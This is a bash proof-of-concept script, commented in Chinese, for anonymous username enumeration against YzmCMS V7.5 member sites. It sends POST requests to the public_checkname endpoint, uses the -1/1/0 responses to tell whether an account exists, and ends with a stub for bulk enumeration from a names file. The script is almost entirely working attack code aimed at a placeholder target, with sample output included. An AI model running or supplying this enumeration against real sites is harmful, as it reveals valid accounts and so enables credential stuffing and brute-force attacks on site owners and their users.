#!/usr/bin/env bash
# YzmCMS V7.5 — 匿名用户名枚举 oracle 复现（user 提供的原始请求形态）
# 前置：目标为 YzmCMS 会员站，/member/index/public_checkname.html 匿名可达
# 判据：body 纯文本 -1=存在  1=不存在  0=格式不合法

TARGET="http://www.target.com"     # 替换为目标域名
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

# 0) 可选：取一个匿名会话（本例实测不依赖 Cookie，但部分二次开发模板会校验会话）
curl -s -A "$UA" -c /tmp/ck.txt "$TARGET/member/index/login.html" -o /dev/null

# 1) 三点校准
for u in admin zzznotexist999 中文名; do
  r=$(curl -s -A "$UA" -b /tmp/ck.txt -X POST \
        "$TARGET/member/index/public_checkname.html" \
        -H 'Content-Type: application/x-www-form-urlencoded' \
        --data-urlencode "username=$u")
  echo "calib  $u -> $r"
done
# 实测回显示例：
#   admin           -> -1
#   zzznotexist999  -> 1
#   中文名          -> 1   （该站未对中文做格式校验，统一落到“不存在”）

# 2) 批量
# while read u; do ... done < names.txt